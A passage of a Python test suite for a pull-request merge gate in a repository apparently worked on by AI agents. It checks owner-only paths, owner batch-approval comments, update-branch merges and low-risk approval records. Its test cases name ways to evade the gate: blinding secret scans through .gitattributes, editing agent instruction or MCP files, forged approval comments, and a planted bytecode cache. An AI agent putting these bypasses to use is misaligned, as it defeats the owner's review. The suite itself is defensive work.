            r"outside kind general.*design/tokens\.json",
        )

    def test_claude_code_instruction_files_outside_the_root_are_owner_only(self):  # R4-01: Claude Code loads these as agent instructions
        names = (
            "CLAUDE.local.md",
            "app/CLAUDE.md",
            "docs/milestones/CLAUDE.md",
            "core/domain/CLAUDE.local.md",
            "app/claude.md",
            "App/CLAUDE.LOCAL.md",
            "app/.claude/skills/x/SKILL.md",
            "firebase/.claude/commands/x.md",
            "x/.Claude/rules/y.md",
        )
        for name in names:
            with self.subTest(name=name):
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general.*" + re.escape(name))
        for name in ("docs/claude-notes.md", "docs/claude.md.txt", "docs/dot.claude-notes/a.md"):  # similar names under docs/ stay general
            with self.subTest(name=name):
                self.assertFalse(merge_ready.owner_only(name))

    def test_files_that_change_what_agents_load_or_what_checks_see_are_owner_only(self):  # R5-01, R5-02, R5-03: owner decision #15 7057687236
        names = (
            ".gitattributes",
            "app/.gitattributes",
            "docs/milestones/.gitattributes",  # `*.kt -diff` blinds the guards and secrets checks
            ".mcp.json",
            "app/.MCP.json",  # project MCP servers load without asking in cloud sessions
            "app/.claude",
            "docs/milestones/.claude",
            "x/.Claude",  # a symlink named .claude is one git entry whose last component is .claude
            ".gitleaks.toml",
            ".gitleaksignore",
            "app/.gitleaksignore",
        )  # gitleaks's own allowlists
        for name in names:
            with self.subTest(name=name):
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general.*" + re.escape(name))
        for name in ("docs/gitattributes.md", "docs/mcp.json.md", "docs/gitleaks-notes.md", "docs/claude-notes.txt"):  # similar names under docs/ stay general
            with self.subTest(name=name):
                self.assertFalse(merge_ready.owner_only(name))

    def test_dotdot_and_a_rename_from_an_owner_only_path_are_refused(self):
        for entry, reason in (
            (file_entry("scripts/../CLAUDE.md"), r"\.\."),
            (file_entry("scripts/x.py", status="renamed", previous="scripts/guards.sh"), r"scripts/guards\.sh"),
        ):
            with self.subTest(reason=reason):
                self.refused(make_api(files=[entry]), reason)

    def test_a_working_draft_sign_off_or_removal_is_still_the_owners(self):
        flip = "@@ -3 +3 @@\n-Status: working draft; not owner-approved (see issue #15).\n+Status: approved by the owner."
        for f in (
            file_entry("docs/PLAN.md", patch=flip),
            {"filename": "docs/PLAN.md", "status": "removed"},
            {"filename": "docs/milestones/M1.md", "status": "renamed", "previous_filename": "docs/milestones/old.md"},
        ):
            with self.subTest(f=f):
                self.refused(make_api(files=[f]), r"(not owner-approved|sign-off|removal)")

    def test_a_working_draft_without_a_patch_is_refused(self):  # R2-05: the API omits the patch of a large diff, so the status line cannot be checked
        self.refused(make_api(files=[file_entry("docs/PLAN.md", patch=None)]), r"no patch")

    def test_every_draft_still_carries_its_status_line(self):  # R2-06: a sign-off PR must also take the file off the draft list
        files = subprocess.run(["git", "ls-files"], cwd=ROOT, capture_output=True, text=True, check=True).stdout.splitlines()
        drafts = [f for f in files if f.casefold() in merge_ready.GENERAL_DRAFT_FILES or f.casefold().startswith(merge_ready.GENERAL_DRAFT_PREFIXES)]
        self.assertGreaterEqual(len(drafts), 2)  # docs/PLAN.md and a milestone doc
        for name in drafts:
            if name.endswith((".md", ".json")):
                with self.subTest(name=name):
                    self.assertIn(merge_ready.DRAFT_STATUS, (ROOT / name).read_text(encoding="utf-8"))

    def test_process_files_from_the_guard_list_are_owner_only(self):  # R1-03: the set comes from pretooluse_guard.PROTECTED, not a second list
        for entry in pretooluse_guard.PROTECTED:
            with self.subTest(entry=entry):
                self.assertTrue(merge_ready.owner_only(entry + ("x" if entry.endswith("/") else "")))
        for name in (
            "scripts/install-hooks.sh",
            "scripts/install_linters.sh",
            "scripts/linters.pins",
            ".tools/bin/shellcheck",
            "app/mark-ready.sh",
            "x/update-branch.sh",
            "scripts/update-branch.sh",
            "docs/milestones/x/mark-ready.sh",
            "docs/milestones/scripts/update-branch.sh",
            "docs/milestones/package.json",
            "docs/milestones/requirements-x.txt",
        ):  # R3-03: the draft exception does not cover wrappers or manifests
            self.refused(make_api(files=[file_entry(name)]), r"outside kind general.*" + re.escape(name))

    # trace: M2-207
    def test_the_document_checks_are_named_in_the_second_layer(self):  # R1-01 of #1389: no longer under the scripts/hooks/ prefix
        self.assertIn("scripts/test_process_docs.py", merge_ready.OWNER_ONLY_FILES)
        self.assertNotIn("scripts/test_process_docs_x.py", merge_ready.OWNER_ONLY_FILES)

    # trace: M2-144.1
    def test_the_size_count_is_named_in_the_second_layer_and_a_general_pr_that_changes_it_is_refused(self):  # R1-01 of #1259
        for name in ("scripts/pr_size.py", "scripts/test_pr_size.py"):
            with self.subTest(name=name):
                self.assertIn(name, merge_ready.OWNER_ONLY_FILES)
                self.refused(make_api(files=[file_entry("README.md"), file_entry(name)]), r"outside kind general.*" + re.escape(name))
        self.assertNotIn("scripts/pr_size_x.py", merge_ready.OWNER_ONLY_FILES)

    def test_approved_product_docs_and_gate_docs_are_owner_only(self):  # R1-04: only the real drafts are not
        for name in (
            "docs/product/flow.md",
            "docs/product/stories.md",
            "docs/product/rubric.md",
            "docs/product/wireframes/01-sign-in-dark.png",
            "docs/ANDROID-BEST-PRACTICES.md",
        ):
            self.refused(make_api(files=[file_entry(name)]), r"outside kind general.*" + re.escape(name))

    def test_every_script_a_required_ci_job_runs_is_owner_only(self):  # R1-05: still true, now because every scripts/ path is
        ci = ci_jobs_fixture.read_single(ROOT)  # M2-206: with the jobs of ci-slow.yml
        found = set(re.findall(r"scripts/[\w./-]+\.(?:py|sh)", ci))
        self.assertLessEqual({"scripts/check_gradle_repos.py", "scripts/release_launch.py"}, found)
        for name in sorted(found):
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))
        for name in ci_scope.SELFTESTS:  # run through `ci_scope.py selftests`, so no literal path in ci.yml (R2-01)
            self.assertTrue(merge_ready.owner_only(name), name)
        self.assertTrue(merge_ready.owner_only("scripts/verify.sh"), "fail-closed: every scripts/ path is owner-only, not only the ones CI runs")

    def test_case_variants_of_owner_only_paths_are_refused(self):  # R1-06
        for name in ("claude.md", ".Claude/settings.local.json", ".Githooks/post-checkout", "Scripts/Hooks/x.py", "DOCS/orchestration.md", "Agents/x.md"):
            self.refused(make_api(files=[file_entry(name)]), r"outside kind general")

    def test_the_common_checks_still_apply(self):
        self.refused(make_api(files=[file_entry(self.ALLOWED[0])], state="behind"), r"mergeable_state.*behind")
        self.refused(make_api(files=[file_entry(self.ALLOWED[0])], checks=[run("guards"), run("tasks")]), r"static.*missing")


C1, M1, M2 = "1" * 40, "2" * 40, SHA  # the approved commit, a first update-branch merge, and the head (a second one)
BASE0, MAIN1, MAIN2 = "4" * 40, "5" * 40, "6" * 40
TREE = "9" * 40  # the tree of every fake update-branch merge, and what the fake `git merge-tree` returns
CID = 7007999999


def commit(sha, parents, message="Edit", tree=TREE):
    return {"sha": sha, "parents": [{"sha": p} for p in parents], "commit": {"message": message, "tree": {"sha": tree}}}


def fake_merge_tree(result=TREE, calls=None, fail=None):
    """Stands in for `git merge-tree --write-tree p1 p2`: the automatic merge's tree, None when it has conflicts, or an error."""

    def merge_tree(p1, p2):
        if calls is not None:
            calls.append((p1, p2))
        if fail:
            raise merge_ready.MergeCheckError(fail)
        return result(p1, p2) if callable(result) else result

    return merge_tree


CURRENT, PREVIOUS = 1088, 1012  # the numbers of the fake state issues
STATE_LIST = f"repos/{REPO}/issues?labels=orchestrator-state&state=all&per_page=100&page="


def state_pages(*items):
    """The issues list by label, as the two pages find_state_issues reads."""
    return {f"{STATE_LIST}1": list(items), f"{STATE_LIST}2": []}


def approval_comment(listed, login="bondo", assoc="OWNER", issue=None, edited=False, line="batch approval: "):
    issue = CURRENT if issue is None else issue
    return {
        "user": {"login": login},
        "author_association": assoc,
        "issue_url": f"https://api.github.com/repos/{REPO}/issues/{issue}",
        "body": f"{line}{listed}\nThanks.",
        "created_at": "2026-11-19T12:00:00Z",
        "updated_at": "2026-11-19T12:05:00Z" if edited else "2026-11-19T12:00:00Z",
    }


def batch_api(listed=None, commits=None, parent_status="behind", comment=None, earlier=None):
    """A PR whose head is M2 (two update-branch merges after the approved commit C1) and a batch approval comment for it."""
    commits = (
        commits
        if commits is not None
        else [commit(C1, [BASE0]), commit(M1, [C1, MAIN1], "Merge branch 'main' into x"), commit(M2, [M1, MAIN2], "Merge branch 'main' into x")]
    )
    api = make_api(files=[file_entry("CLAUDE.md")], commits=commits)
    for main_sha in (MAIN1, MAIN2):
        api.data[f"repos/{REPO}/compare/main...{main_sha}"] = {"status": parent_status, "files": []}
    api.data[f"repos/{REPO}/issues/comments/{CID}"] = comment or approval_comment(listed if listed is not None else f"#{N}@{C1[:7]}")
    for num, merged in (earlier or {}).items():
        api.data[f"repos/{REPO}/pulls/{num}"] = {"merged": merged, "state": "closed" if merged else "open"}
    return api


def facts_output(sha, n=N, **over):
    """What approve_facts.py --low-risk prints, as (exit status, stdout, stderr): every fact PASS unless `over` (label with _ for blanks) says."""
    rows = {
        "1 head": "PASS",
        "3 size": "PASS",
        "3 test-first": "PASS",
        "5 checks": "PASS",
        "6 veto": "PASS",
        "2 low-risk scope": "PASS",
        "2 low-risk labels": "PASS",
        "2 goldens": "PASS",
        "2 task rows": "PASS",
        "4 round": "PASS",
    }
    for key, status in over.items():
        label = key.replace("_", " ").replace("test first", "test-first").replace("low risk", "low-risk")
        rows[next((k for k in rows if k.split(" ", 1)[1] == label), f"4 {label}")] = status
    text = "".join(f"  {k}: {v} why {k.split(' ', 1)[1]}\n" for k, v in rows.items())
    return int("FAIL" in rows.values()), f"PR #{n} @ {sha}\n{text}", ""


def fake_facts(calls=None, result=None, **over):
    """Stands in for the approve_facts.py run at merge."""

    def run_facts(n, sha):
        if calls is not None:
            calls.append((n, sha))
        return result if result is not None else facts_output(sha, n, **over)

    return run_facts


def go_batch(api, sha=M2, flags=("--approval", str(CID)), merge_tree=None, **kwargs):
    kwargs.setdefault("facts_run", fake_facts())
    return go(api, sha=sha, kind="owner-batch", flags=flags, merge_tree=merge_tree or fake_merge_tree(), **kwargs)


class OwnerBatchTests(unittest.TestCase):
    """Kind `owner-batch` (owner decision D1/D2, #15 comment 7007421567): any paths, but only a PR the owner's batch approval lists with a
    head SHA, and only at that head or at a head that adds update-branch merges of main whose tree is git's automatic merge (R1-02 of #245)."""

    def refused(self, api, reason, sha=M2, flags=("--approval", str(CID)), merge_tree=None):
        code, text = go_batch(api, sha=sha, flags=flags, merge_tree=merge_tree)
        self.assertNotEqual(code, 0, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertRegex(text, reason)

    def merged(self, api, sha=M2, **kwargs):
        code, text = go_batch(api, sha=sha, **kwargs)
        self.assertEqual(code, 0, text)
        self.assertEqual(len(api.merged), 1)
        self.assertEqual(api.merged[0][1]["sha"], sha)
        self.assertEqual(api.merged[0][1]["merge_method"], "squash")

    def test_head_equal_to_the_approved_sha_is_merged_with_any_paths(self):
        api = make_api(files=[file_entry("CLAUDE.md"), file_entry(".claude/settings.json")], commits=[commit(SHA, [BASE0])])
        api.data[f"repos/{REPO}/issues/comments/{CID}"] = approval_comment(f"#{N}@{SHA[:7]}")
        self.merged(api, sha=SHA)

    def test_head_after_update_branch_merges_with_gits_automatic_tree_is_merged(self):
        calls = []
        self.merged(batch_api(), merge_tree=fake_merge_tree(calls=calls))
        self.assertEqual(calls, [(C1, MAIN1), (M1, MAIN2)], "each merge is checked from its own two parents")

    def test_the_pr_may_sit_anywhere_in_the_list_when_the_earlier_prs_are_merged(self):
        self.merged(batch_api(listed=f"#70@{'7' * 7}, #71@{'8' * 7}, #{N}@{C1[:7]}, #90@{'9' * 7}", earlier={70: True, 71: True}))

    def test_no_approval_flag_is_a_usage_error_before_any_api_call(self):
        api = batch_api()
        self.assertEqual(go(api, sha=M2, kind="owner-batch")[0], 2)
        self.assertEqual((api.requested, api.merged), ([], []))

    def test_wrong_sha_in_the_approval(self):
        self.refused(batch_api(listed=f"#{N}@{'9' * 7}"), r"approved sha 9{7}.*(not|none)")

    def test_pr_missing_from_the_batch(self):
        self.refused(batch_api(listed=f"#70@{C1[:7]}, #71@{C1[:7]}"), rf"PR {N} is not in the batch approval")

    def test_a_pr_listed_twice_is_ambiguous(self):
        self.refused(batch_api(listed=f"#{N}@{C1[:7]}, #{N}@{M1[:7]}"), r"(twice|duplicate)")

    def test_a_comment_without_an_anchored_batch_approval_first_line(self):  # R1-01: agents post as the owner, so the form is the control
        listed = f"#{N}@{C1[:7]}"
        verbatim = (
            "decision (owner, 2026-11-19 ~11:12 UTC): D1 batch approval: the owner posts ONE ordered list "
            '(e.g. "batch approval: #223@0e12ac0, #222@9b86383") on #15 ...'
        )  # the start of #15 comment 7007421567
        bodies = {
            "no line": f"I think we could merge {listed}",
            "decision record (7007421567)": f"{verbatim}\nbatch approval: {listed}",
            "a request": f"asking the owner for batch approval: {listed} (not approved yet)",
            "a refusal": f"Owner declined the batch approval: {listed}",
            "second line": f"Thanks!\nbatch approval: {listed}",
            "words after the list": f"batch approval: {listed} but only if CI is green",
            "a quoted line": f"> batch approval: {listed}",
            "6 hex": f"batch approval: #{N}@{C1[:6]}",
            "1 hex": f"batch approval: #{N}@{C1[:1]}",
        }
        for name, body in bodies.items():
            with self.subTest(name):
                self.refused(batch_api(comment=approval_comment("", line=body)), r"batch approval")

    def test_notes_in_parentheses_and_blank_lines_before_the_list_are_fine(self):
        listed = f"#70@{'7' * 7} (docs), #{N}@{C1[:7]} (the wrapper PR)"
        self.merged(batch_api(listed=listed, earlier={70: True}, comment=approval_comment(listed, line="\n  batch approval: ")))

    def test_an_owner_relayed_record_with_its_note_is_read(self):  # M1-185: accepted like the owner's own (§7.5, 7378458193 item 2)
        note = "(owner approval in orchestrator session session_013srDQikucJovNzpVGjkgmd at 2026-12-03T11:53Z)"
        self.merged(batch_api(listed=f"#{N}@{C1[:7]} {note}"))
        self.assertEqual(merge_ready.approval_entries(f"batch approval: #{N}@{C1} {note}"), [(N, C1)])

    LR_OK = "(orchestrator session session_013srDQfxCBV8JRUKNYj3D6w, low-risk approval, 7680868799, approve_facts.py PASS)"
    FAKE = file_entry("core/testing/src/main/kotlin/dk/bjarkebjarke/tally/testing/Fake.kt")

    def with_pr(self, note, files, labels=()):
        api = batch_api(listed=f"#{N}@{C1[:7]} {note}")
        api.data[f"repos/{REPO}/pulls/{N}"].update(labels=[{"name": x} for x in labels], changed_files=len(files))
        api.data[f"repos/{REPO}/pulls/{N}/files"] = files
        return api

    def test_a_low_risk_record_is_checked_against_the_paths_and_labels_at_merge(self):  # R1-01 of #894: a note typed without a run
        self.merged(self.with_pr(self.LR_OK, [self.FAKE]))
        kotest = file_entry("app/src/test/kotlin/dk/bjarkebjarke/tally/C.kt", patch="@@ -0,0 +1 @@\n+object C : AbstractProjectConfig()")
        for name, files, labels in (
            ("process file", [file_entry("CLAUDE.md")], ()),
            ("risk:high", [self.FAKE], ("risk:high",)),
            ("area", [self.FAKE], ("area:sync-merge",)),
            ("Kotest config", [kotest], ()),
        ):
            with self.subTest(name):
                self.refused(self.with_pr(self.LR_OK, files, labels), r"low-risk")

    def test_a_low_risk_record_gets_generals_content_checks_and_a_golden_its_label(self):  # R2-01 and R1-01 of #894
        alias, golden = file_entry("app/src/main/res/values/aliases.xml"), file_entry("app/src/test/screenshots/A_en_light.png")
        api = self.with_pr(self.LR_OK, [self.FAKE, alias])
        api.data[f"repos/{REPO}/contents/{alias['filename']}?ref={M2}"] = {
            "content": base64.b64encode(b'<resources><item name="backup_rules" type="xml">@xml/open</item></resources>').decode()
        }
        self.refused(api, r"low-risk record: .*xml resource alias")
        draft = file_entry("docs/PLAN.md", patch="@@ -1,2 +1 @@\n-Status: working draft; not owner-approved (see issue #15).\n # Plan")
        self.refused(self.with_pr(self.LR_OK, [self.FAKE, draft]), r"low-risk record: .*working draft")
        self.refused(self.with_pr(self.LR_OK, [self.FAKE, golden]), r"low-risk record: .*golden-update")
        self.merged(self.with_pr(self.LR_OK, [self.FAKE, golden], ("golden-update",)))

    def test_a_golden_renamed_away_needs_the_label_too(self):  # trace: M2-300 (#899)
        away = file_entry("docs/screens/home.png", status="renamed", patch="", previous="app/src/test/screenshots/Home_light.png")
        why = "a changed golden has no `golden-update` label"
        self.assertIn(why, merge_ready.low_risk_scope([away], set()))
        self.assertNotIn(why, merge_ready.low_risk_scope([away], {"golden-update"}))
        other = file_entry("docs/screens/new.png", status="renamed", patch="", previous="docs/screens/old.png")
        self.assertNotIn(why, merge_ready.low_risk_scope([other], set()))
        self.refused(self.with_pr(self.LR_OK, [self.FAKE, away]), r"low-risk record: .*golden-update")
        self.merged(self.with_pr(self.LR_OK, [self.FAKE, away], ("golden-update",)))

    def test_a_rename_is_checked_by_both_names(self):  # R3-01 of #894: a process file renamed away is a delete of it
        for old in ("REVIEW.md", "docs/ORCHESTRATION.md", "scripts/guards.sh"):
            with self.subTest(old):
                self.refused(self.with_pr(self.LR_OK, [self.FAKE, file_entry("docs/old.svg", status="renamed", patch="", previous=old)]), old)
        self.merged(self.with_pr(self.LR_OK, [file_entry(self.FAKE["filename"], status="renamed", previous=self.FAKE["filename"][:-7] + "Old.kt")]))

    def test_a_dependabot_bump_keeps_the_7412_record(self):  # orchestrator on #894: unchanged until the owner decides (7412178313 item 2)
        old = "(orchestrator session session_013srDQfxCBV8JRUKNYj3D6w, low-risk approval, 7412178313 item 2)"
        pin = file_entry(
            ".github/workflows/ci.yml", patch=f"@@ -1 +1 @@\n-      - uses: actions/checkout@{'a' * 40} # v4\n+      - uses: actions/checkout@{'b' * 40} # v5"
        )
        for files in ([file_entry("gradle/libs.versions.toml"), file_entry("gradle/verification-metadata.xml")], [pin]):
            self.merged(self.with_pr(old, files))
        for files in ([file_entry("CLAUDE.md")], [file_entry(".github/workflows/ci.yml")], [self.FAKE]):
            with self.subTest(files[0]["filename"]):
                self.refused(self.with_pr(old, files), r"low-risk")

    def test_a_low_risk_record_needs_approve_facts_passing_run(self):  # owner decision 7680868799 item 1 (#884; M1-243)
        ok = self.LR_OK
        self.merged(batch_api(listed=f"#{N}@{C1[:7]} (approver session session_013srDQh1pEYyCSyEJNiLWh7)"))  # the approver's record is unchanged
        for bad in (
            "(orchestrator session session_x, low-risk approval, 7680868799)",
            "(low-risk)",
            "(Low-Risk approval, approve_facts.py PASS)",
            "(orchestrator session session_x, low-risk approval, 7680868799, approve_facts.py FAIL)",
            f"{ok} (low-risk approval)",
            "(orchestrator session session_013srDQfxCBV8JRUKNYj3D6w)",  # no low-risk word, no run
            "(orchestrator session session_x, approved)",
            "(orchestrator session session_x, low-risk approval, 7680868799, approve_facts.py PASS) extra",
        ):
            with self.subTest(bad):
                self.refused(batch_api(listed=f"#{N}@{C1[:7]} {bad}"), r"low-risk|batch approval")
        self.assertEqual(merge_ready.low_risk_problems(f"batch approval: #{N}@{C1} {ok}"), [])

    def test_an_approved_sha_prefix_that_two_commits_share_is_refused(self):  # R2-02: the head listed first must not count as the approved commit
        twin = M2[:7] + "c" * 33
        self.refused(batch_api(listed=f"#{N}@{M2[:7]}", commits=[commit(M2, [twin]), commit(twin, [BASE0])]), r"not exactly one of the commits")

    def test_without_an_injected_merge_tree_git_checks_this_pr(self):  # R2-03: the production wiring
        built, calls = [], []
        with mock.patch.object(merge_ready, "GitMergeTree", lambda n: built.append(n) or fake_merge_tree(calls=calls)):
            self.assertEqual(go(batch_api(), sha=M2, kind="owner-batch", flags=("--approval", str(CID)))[0], 0)
        self.assertEqual((built, calls), ([N], [(C1, MAIN1), (M1, MAIN2)]))

    def test_comment_not_by_the_owner_or_not_on_the_state_issue_or_edited(self):
        cases = {
            "login": approval_comment(f"#{N}@{C1[:7]}", login="mallory"),
            "association": approval_comment(f"#{N}@{C1[:7]}", assoc="NONE"),
            "other issue": approval_comment(f"#{N}@{C1[:7]}", issue=16),
            "edited": approval_comment(f"#{N}@{C1[:7]}", edited=True),
            "#150": approval_comment(f"#{N}@{C1[:7]}", issue=150),
        }
        for name, comment in cases.items():
            with self.subTest(name):
                self.refused(batch_api(comment=comment), r"approval comment.*(owner|not on the state issue #1088|edited)")

    def test_anything_but_update_branch_merges_of_main_after_the_approved_sha_is_refused(self):
        merge = commit(M2, [M1, MAIN2], "Merge branch 'main' into x")
        cases = {
            "non-main commit in the middle": dict(commits=[commit(C1, [BASE0]), commit(M1, [C1], "Edit another file"), merge]),
            "non-main commit as the head": dict(commits=[commit(C1, [BASE0]), commit(M2, [C1], "One more edit")]),
            "root commit after the approved sha": dict(commits=[commit(C1, [BASE0]), commit("0" * 40, []), commit(M2, [C1, "0" * 40])]),  # R2-04
            "merge of another branch": dict(parent_status="ahead"),
            "diverged merge": dict(parent_status="diverged"),
            "head not descending from the approved commit": dict(commits=[commit(C1, [BASE0]), commit(M2, [BASE0, MAIN2])]),
        }
        for name, kwargs in cases.items():
            with self.subTest(name):
                self.refused(batch_api(**kwargs), r"(not an update-branch merge of main|descend)")

    def test_an_octopus_merge_after_the_approved_sha_is_refused(self):  # R3-01: only a merge with exactly two parents can be an update-branch merge
        for name, parents in (("main twice", [M1, MAIN1, MAIN2]), ("a third parent that is not main", [M1, MAIN2, C1]), ("one parent", [M1])):
            with self.subTest(name):
                calls = []
                commits = [commit(C1, [BASE0]), commit(M1, [C1, MAIN1], "Merge branch 'main' into x"), commit(M2, parents, "Merge branches into x")]
                self.refused(batch_api(commits=commits), r"not an update-branch merge of main", merge_tree=fake_merge_tree(calls=calls))
                self.assertEqual(calls, [(C1, MAIN1)], "the octopus is refused before git is asked about it")

    def test_a_merge_whose_tree_is_not_gits_automatic_merge_is_refused(self):  # a moved line, an edit or an extra file in the merge commit
        for name, first, second in (("the head merge", TREE, "e" * 40), ("the first of two merges", "e" * 40, TREE)):
            with self.subTest(name):
                self.refused(
                    batch_api(commits=[commit(C1, [BASE0]), commit(M1, [C1, MAIN1], tree=first), commit(M2, [M1, MAIN2], tree=second)]), r"automatic merge"
                )

    def test_a_merge_that_git_cannot_do_without_conflicts_needs_a_fresh_approval(self):  # a hand-resolved conflict
        self.refused(batch_api(), r"conflict.*fresh owner approval", merge_tree=fake_merge_tree(result=None))

    def test_a_failing_merge_check_refuses_instead_of_merging(self):  # fail closed
        api = batch_api()
        code, text = go_batch(api, merge_tree=fake_merge_tree(fail="git fetch of pull/77/head failed"))
        self.assertEqual(code, 1, text)
        self.assertIn("pull/77/head failed", text)
        self.assertEqual(api.merged, [])

    def test_an_earlier_pr_of_the_batch_that_is_not_merged_yet(self):
        self.refused(batch_api(listed=f"#70@{'7' * 7}, #{N}@{C1[:7]}", earlier={70: False}), r"PR 70.*(earlier|not merged)")

    def test_head_moved_and_the_common_checks_still_apply(self):
        api = batch_api()
        api.data[f"repos/{REPO}/commits/{OTHER_SHA}/check-runs"] = [run(c) for c in REQUIRED]
        self.refused(api, r"head .*not", sha=OTHER_SHA)
        api = batch_api()
        api.data[f"repos/{REPO}/pulls/{N}"]["mergeable_state"] = "behind"
        self.refused(api, r"mergeable_state.*behind")


# trace: M2-297
class LowRiskFactsTests(unittest.TestCase):
    """M2-297 (#897): the orchestrator's own record is re-checked at merge by approve_facts.py --low-risk on the approved commit, so that a typed note
    does not merge without the round, golden-note and task-row facts."""

    def api(self, note=OwnerBatchTests.LR_OK):
        api = batch_api(listed=f"#{N}@{C1[:7]} {note}")
        api.data[f"repos/{REPO}/pulls/{N}/files"] = [OwnerBatchTests.FAKE]
        api.data[f"repos/{REPO}/pulls/{N}"].update(changed_files=1)
        return api

    def refused(self, run_facts, reason):
        api = self.api()
        code, text = go_batch(api, facts_run=run_facts)
        self.assertEqual((code, api.merged), (1, []), text)
        self.assertRegex(text, reason)

    def test_the_run_is_for_the_approved_commit_and_a_passing_one_merges(self):
        calls, api = [], self.api()
        code, text = go_batch(api, facts_run=fake_facts(calls))
        self.assertEqual((code, calls, len(api.merged)), (0, [(N, C1)], 1), text)

    def test_every_failed_fact_refuses(self):
        for label in ("round", "goldens", "task_rows", "veto", "size", "test_first", "deferral_R1-01", "low_risk_scope", "low_risk_labels"):
            with self.subTest(label):
                self.refused(fake_facts(**{label: "FAIL"}), "low-risk record: .*why " + label.replace("_", ".").replace("test.first", "test-first"))

    def test_head_and_checks_are_left_to_merge_ready_itself(self):  # an update-branch head is not the approved sha; --wait waits for the checks
        code, text = go_batch(self.api(), facts_run=fake_facts(head="FAIL", checks="FAIL"))
        self.assertEqual(code, 0, text)

    def test_a_run_that_does_not_answer_refuses(self):
        ok = facts_output(C1)[1]
        cases = {
            "API problem": (2, "", "PROBLEM: ApiError: nope"),
            "crash": (1, "", "Traceback"),
            "no output": (0, "", ""),
            "another commit": facts_output(M2),
            "another PR": facts_output(C1, 7),
            "exit 0 with a FAIL line": (0, facts_output(C1, round="FAIL")[1], ""),
            "unknown exit status": (-9, ok, ""),
            "an unreadable line beside a head FAIL": (1, facts_output(C1, head="FAIL")[1] + "  9: FAIL bad\n", ""),
            "exit 1 with every line PASS": (1, ok, "Traceback"),
            "exit 0 with a head FAIL": (0, facts_output(C1, head="FAIL")[1], ""),
        }
        cases.update({f"no {label} line": (0, re.sub(rf"(?m)^  . {label}: .*\n", "", ok), "") for label in ("round", "goldens", "task rows", "veto")})
        for name, result in cases.items():
            with self.subTest(name):
                self.refused(fake_facts(result=result), "low-risk record: .*gave no readable answer")

    def test_a_run_that_cannot_start_refuses(self):
        def boom(n, sha):
            raise merge_ready.MergeCheckError("scripts/approve_facts.py failed to run: TimeoutExpired")

        self.refused(boom, "low-risk record: .*TimeoutExpired")

    def test_the_other_records_do_not_run_it(self):
        bump = "(orchestrator session session_x, low-risk approval, 7412178313 item 2)"
        for note, files in (("(approver session session_x)", [OwnerBatchTests.FAKE]), (bump, [file_entry("gradle/libs.versions.toml")])):
            calls, api = [], self.api(note)
            api.data[f"repos/{REPO}/pulls/{N}/files"] = files
            code, text = go_batch(api, facts_run=fake_facts(calls))
            self.assertEqual((code, calls), (0, []), text)

    def test_the_default_run_is_this_checkouts_script_isolated(self):
        done = subprocess.CompletedProcess([], 0, "out", "err")
        with mock.patch.object(merge_ready.subprocess, "run", return_value=done) as call:
            self.assertEqual(merge_ready.approve_facts_run(N, C1), (0, "out", "err"))
        argv = call.call_args.args[0]
        self.assertEqual(argv[:4], [sys.executable, "-I", "-X", "utf8"])
        self.assertEqual(argv[-6:], [str(ROOT / "scripts" / "approve_facts.py"), "--low-risk", "--pr", str(N), "--sha", C1])
        self.assertRegex(argv[5], r"^pycache_prefix=")
        self.assertLessEqual(call.call_args.kwargs["timeout"], 600 - merge_ready.WAIT_SECONDS - 30, "a --wait call is cut off at 600 s (#1023)")
        for error in (OSError("x"), subprocess.TimeoutExpired("x", 1)):
            with mock.patch.object(merge_ready.subprocess, "run", side_effect=error), self.assertRaises(merge_ready.MergeCheckError):
                merge_ready.approve_facts_run(N, C1)

    def test_a_cache_file_beside_the_sources_is_not_run(self):  # git ignores __pycache__, so the clean-checkout check does not see it
        with tempfile.TemporaryDirectory() as tmp:
            scripts = Path(tmp) / "scripts"
            scripts.mkdir()
            (scripts / "approve_facts.py").write_text(
                "import os, sys\nsys.path.insert(0, os.path.dirname(__file__))\nimport helper\nprint(helper.WHO)\n", encoding="utf-8"
            )
            helper, forged = scripts / "helper.py", Path(tmp) / "forged.py"
            helper.write_text("WHO = 'source'\n", encoding="utf-8")
            forged.write_text("WHO = 'forged'\n", encoding="utf-8")
            py_compile.compile(
                str(forged), cfile=importlib.util.cache_from_source(str(helper)), doraise=True, invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH
            )
            with mock.patch.object(merge_ready, "SCRIPTS_DIR", str(scripts)):
                self.assertEqual(merge_ready.approve_facts_run(N, C1)[1], "source\n")

    def test_a_task_row_no_round_names_refuses_with_the_real_script(self):
        rows = approve_world.tasks_at(approve_world.ROWS, approve_world.NEW_ROWS)
        data = approve_world.lr_world([approve_world.entry("docs/tasks.toml", "+x")], **rows)
        out = io.StringIO()
        code = approve_facts.main(
            ["--low-risk", "--pr", "7", "--sha", approve_world.HEAD],
            api=approve_world.FakeApi(data),
            repo=approve_world.REPO,
            env_session="",
            out=out,
            err=io.StringIO(),
        )
        got = merge_ready.low_risk_fact_problems(7, approve_world.HEAD, lambda n, sha: (code, out.getvalue(), ""))
        self.assertRegex("\n".join(got), r"task rows fails .*new rows no review round names: M1-300")

    def test_the_output_of_the_real_script_is_read(self):  # ties the parser to approve_facts.py's own lines
        golden = [approve_world.entry("app/src/test/screenshots/A_en_light.png")]
        for name, data, want in (("clean", approve_world.lr_world(), None), ("golden without note", approve_world.lr_world(golden), "goldens")):
            with self.subTest(name):
                out, err = io.StringIO(), io.StringIO()
                argv = ["--low-risk", "--pr", "7", "--sha", approve_world.HEAD]
                code = approve_facts.main(argv, api=approve_world.FakeApi(data), repo=approve_world.REPO, env_session="", out=out, err=err)
                got = merge_ready.low_risk_fact_problems(7, approve_world.HEAD, fake_facts(result=(code, out.getvalue(), err.getvalue())))
                if want is None:
                    self.assertEqual(got, [])
                else:
                    self.assertRegex("\n".join(got), want)


# trace: M2-138.1
class StateIssueRotationTests(unittest.TestCase):
    """M1-78, owner decision #15 7076313976: after a rotation an approval on the current or the previous state issue counts, nothing else; the owner,
    unedited and anchored-line checks still hold on both. M2-138.1: both are found by their label (owner decision 7929668571 item 6)."""

    OK = f"#{N}@{C1[:7]}"

    items = ()  # the labelled issues of the fake repository; none: the ones batch_api serves

    @contextlib.contextmanager
    def rotated(self, current=400, previous=15, *older):
        self.items = (labelled(current), *([] if previous is None else [closed_issue(previous, 9)]), *older)
        yield
        self.items = ()

    def code(self, comment):
        api = batch_api(comment=comment)
        if self.items:
            api.data.update(state_pages(*self.items))
        code, text = go_batch(api)
        return code, text, api.merged

